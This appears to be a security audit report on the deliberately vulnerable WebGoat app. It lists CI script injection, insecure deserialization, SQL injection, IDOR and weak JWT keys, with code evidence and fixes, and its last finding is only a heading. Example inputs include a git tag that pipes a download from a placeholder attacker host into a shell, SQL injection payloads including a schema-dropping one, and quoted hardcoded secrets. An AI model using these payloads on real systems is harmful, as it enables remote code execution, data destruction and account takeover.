
## .github/workflows/build.yml

### [MEDIUM] Third-party GitHub Actions pinned to mutable tags instead of commit SHAs
- **File**: `.github/workflows/build.yml:19`
- **CWE**: CWE-829
- **Evidence**:
```
              -   name: Checkout git repository
                  uses: actions/checkout@v7
              -   name: Setup python
                  uses: actions/setup-python@v7
...
              -   name: Pre-commit checks
                  uses: pre-commit/action@v3.0.1
              -   name: pre-commit-c-lite
                  uses: pre-commit-ci/lite-action@v1.2.0
```
- **Explanation**: Every action is referenced by a mutable version tag (`@v7`, `@v3.0.1`, `@v1.2.0`) rather than a full commit SHA. Tags in the upstream repositories can be re-pointed at any commit by the upstream owner (or by an attacker who compromises that account). Because these actions execute with the workflow's token and repository write/read scope, a hijacked tag results in arbitrary code execution inside the CI runner and token exfiltration. Pinning to full commit SHAs (with an update bot) removes this supply-chain risk. The same applies to `actions/checkout@v7` (line 41) and the local composite action `./.github/actions/java-setup` (lines 25, 43), which is taken from the PR branch and therefore fully attacker-controlled in `pull_request` runs.

### [MEDIUM] Workflow runs untrusted pull-request code with default (broad) GITHUB_TOKEN permissions
- **File**: `.github/workflows/build.yml:2`
- **CWE**: CWE-732
- **Evidence**:
```
on:
    pull_request:
        paths-ignore:
            - '.txt'
            - 'LICENSE'
            - 'docs/**'
        branches: [ main ]
```
- **Explanation**: The workflow is triggered on `pull_request` and then checks out and builds the PR head (`actions/checkout@v7` defaults to the PR merge ref) and executes it via `mvn verify` and the pre-commit hooks, which run arbitrary code from the contributor's branch. No `permissions:` block is declared, so the job inherits the repository/org default `GITHUB_TOKEN` scope, which in many organizations is `contents: write` or broader. A malicious PR can therefore modify repository contents, publish releases, or read/write artifacts and metadata using the token. Declaring an explicit minimal `permissions: contents: read` (and using `pull_request_target` only with a strict fork check) limits the blast radius of attacker-supplied build code.

## .github/workflows/release.yml

### [HIGH] Script injection via untrusted tag name interpolated into shell commands
- **File**: `.github/workflows/release.yml:25`
- **CWE**: CWE-78
- **Evidence**:
```
        - name: "Set labels for ${{ github.ref }}"
          run: |
            echo "WEBGOAT_TAG_VERSION=${{ github.ref_name }}" >> $GITHUB_ENV
            WEBGOAT_MAVEN_VERSION=${{ github.ref_name }}
            echo "WEBGOAT_MAVEN_VERSION=${WEBGOAT_MAVEN_VERSION:1}" >> $GITHUB_ENV
        - name: Build with Maven
          run: |
            mvn --no-transfer-progress versions:set -DnewVersion=${{ env.WEBGOAT_MAVEN_VERSION }}
```
- **Explanation**: The workflow is triggered by `push` on tags matching `v*`, and `github.ref_name` is fully attacker-influenced text that is substituted into the `run:` script *before* the shell parses it. Git ref names forbid spaces, `~`, `^`, `:`, `?`, `*`, `[`, `\` and control characters, but they **do** allow `$`, `(`, `)`, `;`, `&`, `|`, quotes and backticks. A tag such as `v1.0$(curl${IFS}attacker/x|sh)` or `v1.0;id` therefore yields:
  - line 25: `echo "WEBGOAT_TAG_VERSION=v1.0$(curl ... |sh)"` → the command substitution is executed by the shell inside double quotes, and the output is written into `$GITHUB_ENV`.
  - line 26/30: the value is stored in `WEBGOAT_MAVEN_VERSION` and later expanded **unquoted** on line 30 (`-DnewVersion=${{ env.WEBGOAT_MAVEN_VERSION }}`), so a tag containing `;`/`|`/`&` executes arbitrary commands in the build step.
  Impact: arbitrary command execution in the release runner with `contents: write` (GITHUB_TOKEN), plus access to `secrets.DOCKERHUB_USERNAME` / `secrets.DOCKERHUB_TOKEN` in the same job, allowing an attacker who can create/push a tag (or who can influence a tag name via a compromised maintainer account or a PR-triggered tag) to exfiltrate Docker Hub credentials and push malicious `webgoat/webgoat:latest` images to all downstream users. The same tainted value is also used for the Docker image tags (lines 68, 81) and the commit/PR messages (lines 117, 124).
  Fix: never interpolate `${{ github.ref_name }}` directly into `run:` blocks; pass it through `env:` (e.g. `env: TAG: ${{ github.ref_name }}`) and reference `"$TAG"` quoted, and validate it against a strict regex (`^v[0-9]+\.[0-9]+(\.[0-9]+)?$`) before use.

### [MEDIUM] Third-party GitHub Actions pinned to mutable tags (supply-chain risk)
- **File**: `.github/workflows/release.yml:37`
- **CWE**: CWE-829
- **Evidence**:
```
        - name: "Create release"
          uses: softprops/action-gh-release@v3
...
        - name: "Push the changes to new branch"
          uses: devops-infra/action-commit-push@v1.5.0
...
        - name: Create PR
          uses: devops-infra/action-pull-request@v1.4.0
```
- **Explanation**: `softprops/action-gh-release`, `devops-infra/action-commit-push` and `devops-infra/action-pull-request` are referenced by mutable version tags rather than by full commit SHA. These tags can be re-pointed by the upstream repository owner (or by anyone who compromises it) at any time, and the workflow runs them with `contents: write` and `pull-requests: write` and with Docker Hub credentials in the job environment. A malicious upstream update would execute attacker code in the release pipeline and could steal `secrets.DOCKERHUB_TOKEN` / `GITHUB_TOKEN` and push backdoored images. Pin all third-party actions to full commit SHAs (and enable Dependabot for updates).

## Dockerfile

_No vulnerabilities found._

## pom.xml

### [HIGH] Vulnerable XStream 1.4.5 dependency (known deserialization RCE / DoS CVEs)
- **File**: `pom.xml:112`
- **CWE**: CWE-502 (Deserialization of Untrusted Data) / CWE-1104 (Use of Unmaintained Third Party Components)
- **Evidence**:
```
    <xstream.version>1.4.5</xstream.version>
...
        <dependency>
          <groupId>com.thoughtworks.xstream</groupId>
          <artifactId>xstream</artifactId>
          <version>${xstream.version}</version>
        </dependency>
...
      <dependency>
        <groupId>com.thoughtworks.xstream</groupId>
        <artifactId>xstream</artifactId>
      </dependency>
```
- **Explanation**: XStream is pinned to 1.4.5 (released 2016) and is a *compile/runtime* dependency of the application, not merely managed. Versions before 1.4.18 are affected by multiple published CVEs, including CVE-2021-39139 (arbitrary file creation via crafted input), CVE-2021-39140 (arbitrary file deletion), CVE-2021-39141 (DoS via deeply nested XML causing stack exhaustion), and the earlier CVE-2021-21341…CVE-2021-21351 family of RCE/DoS issues caused by the default permissive type-permission model. Any endpoint that deserializes attacker-supplied XML with this XStream instance (WebGoat contains an XStream-based lesson) allows an unauthenticated or low-privileged attacker to instantiate arbitrary gadget classes, leading to remote code execution, arbitrary file write/delete, or denial of service. The dependency should be upgraded to a current 1.4.x release (>= 1.4.21) and/or XStream should be configured with an explicit allow-list of permitted types (`XStream.setupDefaultSecurity` / `addPermission`) before any untrusted input is parsed.

## src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java

### [CRITICAL] Insecure deserialization with side effects during `readObject` (deserialization gadget)
- **File**: `src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java:46`
- **CWE**: CWE-502
- **Evidence**:
```java
private void readObject(ObjectInputStream stream) throws Exception {
  // unserialize data so taskName and taskAction are available
  stream.defaultReadObject();
  ...
  if ((taskAction.startsWith("sleep") || taskAction.startsWith("ping"))
      && taskAction.length() < 22) {
    log.info("about to execute: {}", taskAction);
    try {
      Process p = Runtime.getRuntime().exec(taskAction);
```
- **Explanation**: The class implements a custom `readObject` that performs OS command execution as a side effect of deserialization. Any endpoint that deserializes untrusted data (e.g. a cookie, request body, or stored session object) with `ObjectInputStream` allows an attacker to supply a crafted `VulnerableTaskHolder` payload whose `taskAction` field triggers `Runtime.getRuntime().exec(...)` on the server. The "outdated" time guard is not a security control: `requestedExecutionTime` is itself attacker-controlled in the serialized stream, so the attacker simply sets it to a value within the last 10 minutes to pass the check. The `startsWith("sleep"/"ping")` filter is also trivially bypassable in practice (e.g. by placing a `sleep`/`ping` executable earlier in the server's `PATH`, or by using arguments such as `ping -c1 127.0.0.1` to probe internal hosts), and the length limit of 22 characters still permits meaningful argument injection. Impact: remote code execution / arbitrary process execution on the application host.

### [HIGH] OS command execution with attacker-controlled command string
- **File**: `src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java:67`
- **CWE**: CWE-78
- **Evidence**:
```java
Process p = Runtime.getRuntime().exec(taskAction);
BufferedReader in = new BufferedReader(new InputStreamReader(p.getInputStream()));
String line = null;
while ((line = in.readLine()) != null) {
  log.info(line);
}
```
- **Explanation**: `taskAction` is fully attacker-controlled data taken straight from the deserialized stream and passed to `Runtime.exec(String)`, which tokenizes the string on whitespace and executes the first token as a program with the remainder as arguments. There is no allow-list of valid values, no validation of the executable name, and no restriction on arguments. Combined with the deserialization path above, a remote attacker can cause the server to launch processes and can influence their arguments (e.g. `ping` with attacker-chosen hosts for internal network probing, or `sleep` with long durations for denial of service). The output of the process is also written to the application log, enabling information disclosure.

## src/main/java/org/owasp/webgoat/container/MvcConfiguration.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java

### [HIGH] Passwords stored and compared in plaintext (NoOpPasswordEncoder)
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:96-99`
- **CWE**: CWE-256, CWE-916
- **Evidence**:
```java
  @Bean
  public NoOpPasswordEncoder passwordEncoder() {
    return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
  }
```
- **Explanation**: `NoOpPasswordEncoder` performs no hashing at all — passwords are persisted and compared as cleartext. Any database dump, backup, log, or SQL-injection read exposes every user's credentials in reusable form, and credentials reused elsewhere become immediately compromised. A bcrypt/argon2/PBKDF2 encoder should be used instead.

### [MEDIUM] CSRF protection disabled for all state-changing endpoints
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:71`
- **CWE**: CWE-352
- **Evidence**:
```java
          .csrf(csrf -> csrf.disable())
```
- **Explanation**: With CSRF tokens disabled, any authenticated user's browser can be made to issue arbitrary POST/PUT/DELETE requests to the application (e.g. changing account settings, registering users, or triggering administrative actions) from a malicious third-party page, since the browser automatically attaches the session cookie. This enables cross-site request forgery attacks against the authenticated session.

### [MEDIUM] Actuator endpoints exposed without authentication
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:45-46`
- **CWE**: CWE-306, CWE-200
- **Evidence**:
```java
                          "/actuator/**")
                      .permitAll()
```
- **Explanation**: All Spring Boot Actuator endpoints (env, configprops, beans, mappings, heapdump, loggers, shutdown) are reachable by unauthenticated users. This leaks internal configuration, secrets, classpath and bean details, and in some configurations allows `shutdown` or `heapdump` to be invoked, enabling denial of service and further credential disclosure.

### [MEDIUM] Unauthenticated mail injection endpoint
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:50-51`
- **CWE**: CWE-306, CWE-284
- **Evidence**:
```java
                  .requestMatchers(HttpMethod.POST, "/mail")
                      .permitAll()
```
- **Explanation**: The mailbox receiver accepts POSTs from anyone without authentication or authorization. An attacker can forge and inject arbitrary e-mail content into any user's mailbox (spoofed phishing mail, malicious links/HTML rendered in the app), and can flood the endpoint for denial of service. The endpoint should require authentication and verify the recipient matches the authenticated user.

### [LOW] Security response headers disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:72`
- **CWE**: CWE-693
- **Evidence**:
```java
          .headers(headers -> headers.disable())
```
- **Explanation**: Disabling the default Spring Security headers removes `X-Frame-Options`/`frame-ancestors`, `X-Content-Type-Options`, `Cache-Control` and HSTS. This weakens clickjacking and MIME-sniffing protections and allows framing of the application for UI redress attacks.

## src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java

### [MEDIUM] Missing authorization check allows any user to delete all users' mail
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:67`
- **CWE**: CWE-862 (Missing Authorization) / CWE-284 (Improper Access Control)
- **Evidence**:
```java
  @DeleteMapping("/mail")
  @ResponseStatus(HttpStatus.ACCEPTED)
  public void deleteAllMail() {
    mailboxRepository.deleteAll();
  }
```
- **Explanation**: The endpoint performs a global `deleteAll()` on the mailbox repository with no ownership or role check, unlike the read endpoints (`/mail`, `/mail/count`) which scope queries to `authentication.getName()`. Any authenticated (or even unauthenticated, depending on the filter chain) user can issue `DELETE /mail` and wipe every user's mailbox, including mail that other lessons rely on (e.g. WebWolf confirmation links), causing denial of service and loss of in-progress lesson state for all users. The delete should be scoped to the authenticated recipient (e.g. `deleteByRecipient(username)`) or restricted to an administrative role.

### [LOW] Unrestricted recipient field permits sending mail to arbitrary users
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:58`
- **CWE**: CWE-284 (Improper Access Control)
- **Evidence**:
```java
  @PostMapping("/mail")
  @ResponseStatus(HttpStatus.CREATED)
  public void sendEmail(@RequestBody Email email) {
    email.setTime(LocalDateTime.now());
    mailboxRepository.save(email);
  }
```
- **Explanation**: The deserialized `Email` body is persisted as-is, so the caller controls `recipient` (and `from`/`subject`/`content`). Any user can therefore inject unsolicited messages into another user's mailbox, and since the mailbox is rendered in the application's own look and feel, message content is a stored-content injection vector if the template does not escape it. The endpoint should derive the recipient from the authenticated principal (or restrict sending to lesson-specific service accounts) rather than trusting client-supplied values.

## src/main/java/org/owasp/webgoat/container/users/UserService.java

### [HIGH] SQL Injection via username in dynamic `CREATE SCHEMA` statement
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:78`
- **CWE**: CWE-89
- **Evidence**:
```java
private void createLessonsForUser(WebGoatUser webGoatUser) {
  jdbcTemplate.execute("CREATE SCHEMA \"" + webGoatUser.getUsername() + "\" authorization dba");
  flywayLessons.apply(webGoatUser.getUsername()).migrate();
}
```
- **Explanation**: The username is concatenated directly into a SQL statement executed via `JdbcTemplate.execute(String)`. The username originates from user-supplied registration data (`addUser(username, password)`), and the only quoting applied is a double quote, which is trivially escaped by embedding a `"` in the username (e.g. `foo" ; DROP SCHEMA public CASCADE; --`). Because the value is not bound as a parameter, an attacker can break out of the quoted identifier and inject arbitrary SQL, allowing schema/table manipulation or destruction of the application database, and potentially privilege escalation within the DB. The same unvalidated value is also passed to `flywayLessons.apply(...)`, which uses it to locate/apply migrations for that schema, so injected names can also influence migration execution. The fix is to validate the username against a strict allow-list pattern (e.g. `^[A-Za-z0-9_.-]+$`) and/or use a parameterized/identifier-safe API rather than string concatenation.

### [MEDIUM] Password reset overwrites account without verifying ownership or authorization
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:94-100`
- **CWE**: CWE-620
- **Evidence**:
```java
public void resetPassword(String username, String newPassword) {
  WebGoatUser existing = userRepository.findByUsername(username);
  if (existing == null) {
    throw new UsernameNotFoundException("User not found: " + username);
  }
  userRepository.save(new WebGoatUser(username, newPassword, existing.getRole()));
}
```
- **Explanation**: The method performs no verification of the caller's identity, no old-password check, and no token/secret validation — it simply sets the new password for any existing username. Any controller or service that exposes this to a request (e.g. a "forgot password" or admin endpoint) allows an unauthenticated or low-privileged attacker to take over arbitrary accounts, including privileged roles, since the existing role is preserved. Additionally, the new password is stored in plain text (NoOpPasswordEncoder), so a database read exposes all credentials directly.

## src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java

### [HIGH] Authentication bypass: security-question verification ignores submitted keys and the target user
- **File**: `src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java:57`
- **CWE**: CWE-287 (Improper Authentication) / CWE-639 (Authorization Bypass Through User-Controlled Key)
- **Evidence**:
```java
  public boolean verifyAccount(Integer userId, HashMap<String, String> submittedQuestions) {
    // short circuit if no questions are submitted
    if (submittedQuestions.entrySet().size() != secQuestionStore.get(verifyUserId).size()) {
      return false;
    }

    if (submittedQuestions.containsKey("secQuestion0")
        && !submittedQuestions
            .get("secQuestion0")
            .equals(secQuestionStore.get(verifyUserId).get("secQuestion0"))) {
      return false;
    }

    if (submittedQuestions.containsKey("secQuestion1")
        && !submittedQuestions
            .get("secQuestion1")
            .equals(secQuestionStore.get(verifyUserId).get("secQuestion1"))) {
      return false;
    }

    // else
    return true;
  }
```
- **Explanation**: Two flaws combine into a full bypass of the account-verification step:
  1. The `userId` parameter is never used — the method always validates against the hard-coded `verifyUserId` (1223445) store, so a verification request for *any* user is answered using (and effectively authorizes) that single account's data.
  2. The answer checks are guarded by `containsKey(...)`. If the attacker submits a map with the same number of entries (2) but with **different keys** (e.g. `{"a":"x","b":"y"}`), both `containsKey` conditions are false, so neither `return false` branch executes and the method falls through to `return true`. The answers are never actually compared to the stored security-question answers.

  Consequently, an attacker can bypass the security-question challenge by POSTing two arbitrary key/value pairs (or by omitting the correct answers entirely), causing `verifyAccount` to return `true` and the account-verification/registration flow to be completed without knowledge of the secret answers. The `didUserLikelylCheat` helper only produces feedback and does not block the flow, so it provides no protection.

## src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java

### [HIGH] SQL Injection via string concatenation in login query
- **File**: `src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java:43-49`
- **CWE**: CWE-89
- **Evidence**:
```java
        PreparedStatement statement =
            connection.prepareStatement(
                "select password from challenge_users where userid = '"
                    + username_login
                    + "' and password = '"
                    + password_login
                    + "'");
```
- **Explanation**: The SQL statement is built by concatenating user-supplied values, so `PreparedStatement` provides no protection. Although `username_login` is constrained to the literal `"Larry"`, `password_login` is fully attacker-controlled and injected verbatim into the `password` comparison. A payload such as `' or '1'='1` (or `' OR 1=1 -- `) alters the query logic so that the WHERE clause is always true, `resultSet.next()` returns a row, and the attacker is authenticated as Larry, obtaining the challenge flag. This is a classic authentication-bypass SQL injection. The fix is to use true parameter binding (`connection.prepareStatement("select password from challenge_users where userid = ? and password = ?")` with `setString` calls) or, better, to compare password hashes in application code.

## src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java

### [MEDIUM] RSA key generation uses a randomly selected small public exponent (e.g. 3), enabling low-exponent attacks
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java:29-46`
- **CWE**: CWE-326 (Inadequate Encryption Strength) / CWE-327 (Use of a Broken or Risky Cryptographic Algorithm)
- **Evidence**:
```java
private static final BigInteger[] FERMAT_PRIMES = {
  BigInteger.valueOf(3),
  BigInteger.valueOf(5),
  BigInteger.valueOf(17),
  BigInteger.valueOf(257),
  BigInteger.valueOf(65537)
};
...
RSAKeyGenParameterSpec kpgSpec =
    new RSAKeyGenParameterSpec(
        2048, FERMAT_PRIMES[new SecureRandom().nextInt(FERMAT_PRIMES.length)]);
```
- **Explanation**: The public exponent is chosen at random from a set that includes the tiny values 3, 5 and 17. RSA with a small public exponent is cryptographically weak: with e = 3 an attacker who observes ciphertexts/signature-related values can often recover the plaintext directly (Håstad's broadcast / Coppersmith low-exponent attacks), and small-e keys are also far more likely to be generated with exploitable properties (e.g. short-padded messages, cube-root recoverable). The exponent must be a fixed, standard value (65537) and the key generation must be deterministic in that respect; the random selection here also makes key generation non-reproducible and unpredictable in a way that weakens the security guarantees of the scheme.

### [LOW] Signature value written to application logs at INFO level
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java:74`
- **CWE**: CWE-532 (Insertion of Sensitive Information into Log File)
- **Evidence**:
```java
log.info("signe the signature with result: {}", signature);
```
- **Explanation**: The produced signature (a security-critical value that can be replayed against any verifier accepting it) is emitted to the log at INFO level, where it is typically persisted in plaintext log files, shipped to log aggregators, and readable by lower-privileged operators. This weakens the integrity guarantee of the signature and can allow an attacker with log access to reuse the signature. The value should be logged at DEBUG level at most, and never the private key material.

## src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java

### [MEDIUM] Use of broken cryptographic hash algorithm (MD5)
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:39-42`
- **CWE**: CWE-328
- **Evidence**:
```java
MessageDigest md = MessageDigest.getInstance("MD5");
md.update(secret.getBytes());
byte[] digest = md.digest();
md5Hash = DatatypeConverter.printHexBinary(digest).toUpperCase();
```
- **Explanation**: MD5 is cryptographically broken (practical collision and preimage attacks; full MD5 collisions are trivial to generate). Any code path that relies on MD5 for integrity, password storage, or signature purposes can be subverted. Here the MD5 digest of a low-entropy secret is published to the client, and the corresponding plaintext secret is kept in the session and later accepted as the "answer" — meaning the whole scheme provides no real protection: the digest is trivially reversible against the tiny dictionary of candidate secrets, and the same secret is reused for the SHA-256 challenge, so cracking one yields both. MD5 should be replaced with SHA-256 (or better, a salted password KDF such as bcrypt/Argon2 for password material).

### [LOW] Non-cryptographic PRNG used to select secret material
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:37`
- **CWE**: CWE-330
- **Evidence**:
```java
String secret = SECRETS[new Random().nextInt(SECRETS.length)];
```
- **Explanation**: `java.util.Random` is a linear congruential generator whose output is fully predictable from a small number of observed outputs; it is not suitable for generating secrets, tokens, or keys. An attacker who observes one or two generated values (or the resulting hash) can predict subsequent selections, defeating the intent of the challenge and any similar use of this pattern elsewhere in the codebase. Use `SecureRandom` for security-relevant randomness.

### [LOW] Hardcoded secret values embedded in source
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:28`
- **CWE**: CWE-798
- **Evidence**:
```java
public static final String[] SECRETS = {"secret", "admin", "password", "123456", "passw0rd"};
```
- **Explanation**: A fixed, source-embedded list of weak/common credentials is used as the secret material and stored in the HTTP session as the expected answer. Because the values are hardcoded and publicly known (and the list is only 5 common passwords), the "hash cracking" exercise offers no real security value, and any reuse of this pattern in production code would amount to hardcoded credentials. Secrets should be generated at runtime with a CSPRNG and stored hashed with a salt.

## src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java

### [HIGH] Insecure deserialization of untrusted user-supplied data
- **File**: `src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java:42-45`
- **CWE**: CWE-502
- **Evidence**:
```java
try (ObjectInputStream ois =
    new ObjectInputStream(new ByteArrayInputStream(Base64.getDecoder().decode(b64token)))) {
  before = System.currentTimeMillis();
  Object o = ois.readObject();
```
- **Explanation**: The `token` request parameter is Base64-decoded and passed directly to `ObjectInputStream.readObject()` with no class filtering, no `ObjectInputFilter`, and no allow-list of permitted classes. Any attacker who can reach the endpoint can submit a crafted serialized gadget chain (e.g. via ysoserial-style payloads using commons-collections, spring, etc. present on the classpath) and trigger arbitrary code execution, arbitrary file writes, or SSRF in the server process. The `instanceof VulnerableTaskHolder` check happens only *after* `readObject()` has already executed the deserialization side effects, so it provides no protection. The only mitigation present is a timing check on the deserialization duration, which is trivially bypassed and is not a security control.

## src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java

### [HIGH] Predictable / weak session identifier generation enabling session hijacking
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:25-32`
- **CWE**: CWE-330 (Use of Insufficiently Random Values) / CWE-340 (Predictability of Session ID)
- **Evidence**:
```java
private static long id = new Random().nextLong() & Long.MAX_VALUE;
...
private static final Supplier<String> GENERATE_SESSION_ID =
    () -> ++id + "-" + Instant.now().toEpochMilli();
public static final Supplier<Authentication> AUTHENTICATION_SUPPLIER =
    () -> Authentication.builder().id(GENERATE_SESSION_ID.get()).build();
```
- **Explanation**: Session identifiers are built from a monotonically increasing counter (`++id`) plus the current epoch millisecond timestamp, seeded from `java.util.Random` (a non-cryptographic PRNG). Both components are trivially guessable: an attacker who observes one valid session ID (e.g. from a URL, log, or the response to a failed login) can derive the counter value and the timestamp, and enumerate nearby IDs to obtain another user's session token. The ID is then accepted as proof of identity:
```java
if (StringUtils.isNotEmpty(authentication.getId())
    && sessions.contains(authentication.getId())) {
  authentication.setAuthenticated(true);
  return authentication;
}
```
Because the ID space is small and sequential, an attacker can brute-force or predict valid IDs and be granted `authenticated = true` without any credentials, resulting in full account/session takeover. Session IDs must be generated with `SecureRandom` and a cryptographically large, unpredictable value.

### [MEDIUM] Authentication bypass by supplying an arbitrary session ID that matches the in-memory session queue
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:40-44`
- **CWE**: CWE-287 (Improper Authentication)
- **Evidence**:
```java
if (StringUtils.isNotEmpty(authentication.getId())
    && sessions.contains(authentication.getId())) {
  authentication.setAuthenticated(true);
  return authentication;
}
```
- **Explanation**: The provider treats possession of a string present in the server-side `sessions` queue as sufficient authentication, with no binding to the requesting user's principal, no expiry, and no validation of the session's origin. Combined with the predictable ID scheme above, any client that supplies a guessed/derived ID is marked authenticated. Additionally, `authorizedUserAutoLogin()` (lines 55-61) silently creates and registers an authenticated session for a random user with 25% probability on every login attempt, so an attacker can simply retry logins until an auto-generated authenticated session is issued and then reuse its ID. Authentication decisions must be tied to verified credentials and a cryptographically random, expiring, server-side session token.

## src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java

### [HIGH] Insecure Direct Object Reference (IDOR) — editing other users' profiles without authorization check
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java:51`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key), CWE-862 (Missing Authorization)
- **Evidence**:
```java
UserProfile currentUserProfile = new UserProfile(userId);
if (userSubmittedProfile.getUserId() != null
    && !userSubmittedProfile.getUserId().equals(authUserId)) {
  currentUserProfile.setColor(userSubmittedProfile.getColor());
  currentUserProfile.setRole(userSubmittedProfile.getRole());
  userSessionData.setValue("idor-updated-other-profile", currentUserProfile);
```
- **Explanation**: The endpoint takes the target user identifier straight from the URL path (`/IDOR/profile/{userId}`) and never verifies that the authenticated session user is permitted to modify that account. The only comparison performed is against the *submitted body* `userId`, not against the path variable, so an attacker simply supplies a different `userId` in the body (or omits it) while pointing the path at a victim account. The victim's profile is then loaded and overwritten with attacker-supplied `color` and `role` values, and the modified profile is persisted in the session. This allows any authenticated user to tamper with arbitrary other users' profile data, including escalating the target's role (`setRole`) — a full horizontal/vertical privilege-escalation IDOR.

## src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java

### [MEDIUM] Insecure Direct Object Reference – no horizontal access control on user profile endpoint
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java:43-59`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key)
- **Evidence**:
```java
public AttackResult completed(@PathVariable("userId") String userId) {
  Object obj = userSessionData.getValue("idor-authenticated-as");
  if (obj != null && obj.equals("tom")) {
    String authUserId = (String) userSessionData.getValue("idor-authenticated-user-id");
    if (userId != null && !userId.equals(authUserId)) {
      UserProfile requestedProfile = new UserProfile(userId);
      // secure code would ensure there was a horizontal access control check prior to dishing up
      // the requested profile
      if (requestedProfile.getUserId() != null
          && requestedProfile.getUserId().equals("2342388")) {
        return success(this)
            .feedback("idor.view.profile.success")
            .output(requestedProfile.profileToMap().toString())
            .build();
```
- **Explanation**: The endpoint takes the target user identifier directly from the URL path (`/IDOR/profile/{userId}`) and loads/returns that user's profile without verifying that the authenticated session user is authorized to view it. The only check performed is that the requested ID differs from the caller's own ID (`!userId.equals(authUserId)`), which is the opposite of an authorization check — it merely prevents self-access. Any authenticated user (e.g. session value `idor-authenticated-as = tom`) can enumerate arbitrary `userId` values and retrieve other users' profile data (PII in `profileToMap()`), i.e. horizontal privilege escalation / IDOR. The hardcoded comparison against `"2342388"` is only the lesson's success condition and provides no real access control. Fix: compare the requested `userId` against the session's authenticated user ID and reject mismatches (or enforce an explicit owner/relationship check) before returning the profile.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java

### [HIGH] Hardcoded JWT signing key and user password embedded in source
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:45-46`
- **CWE**: CWE-798 (Use of Hard-coded Credentials) / CWE-321 (Use of Hard-coded Cryptographic Key)
- **Evidence**:
```java
public static final String PASSWORD = "bm5nahSkxCXZkKRy4";
private static final String JWT_PASSWORD = "bm5n3SkxCX4kKRy4";
```
- **Explanation**: The account password and, more critically, the HS512 HMAC signing secret used to sign and verify all access tokens are hardcoded in the source and published in the repository. Anyone with read access to the code (or to the artifact) can forge arbitrary JWTs — e.g. set `{"user":"Tom","admin":true}` — and sign them with the known key, bypassing authentication and authorization entirely on every endpoint that trusts these tokens (`/JWT/refresh/checkout`, `/JWT/refresh/newToken`). The key is also a short, low-entropy string rather than a randomly generated 512-bit secret, making brute force trivial. The signing key should be generated at runtime from a secure random source and stored outside the source tree (e.g. environment/secret manager), and the user credential should be stored as a salted hash.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java

### [MEDIUM] Weak, predictable JWT HMAC signing key (insufficient entropy / hardcoded credential material)
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:34-38`
- **CWE**: CWE-321 (Use of Hard-coded Cryptographic Key) / CWE-330 (Use of Insufficiently Random Values)
- **Evidence**:
```java
public static final String[] SECRETS = {
  "victory", "business", "available", "shipping", "washington"
};
public static final String JWT_SECRET =
    TextCodec.BASE64.encode(SECRETS[new Random().nextInt(SECRETS.length)]);
```
- **Explanation**: The HS256 signing key is not a random 256-bit secret; it is one of five hardcoded English words, merely Base64-encoded (Base64 is an encoding, not a hash, so the effective keyspace is 5 strings). The selection also uses `java.util.Random`, a non-cryptographic PRNG whose output is trivially reproducible from a few observed values, and the field is `public static final`, so the key material is exposed to any code in the JVM and to anyone reading the published source. Any attacker who obtains a token from the unauthenticated `GET /JWT/secret/gettoken` endpoint can brute-force the key offline in a handful of attempts (or simply try the five known words), then forge arbitrary tokens with any `username`, `Role`, `sub`, and `aud` claims. The verification endpoint `POST /JWT/secret` accepts any token signed with that key, so a forged token with `username=WebGoat` (or any privileged role) is accepted as valid — full authentication/authorization bypass. The key should be generated with `SecureRandom` over at least 256 bits of entropy and kept out of source control.

_No other exploitable issues (no injection, XSS, or deserialization flaw) are present in this file._

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java

### [HIGH] Hardcoded weak JWT signing secret allows token forgery
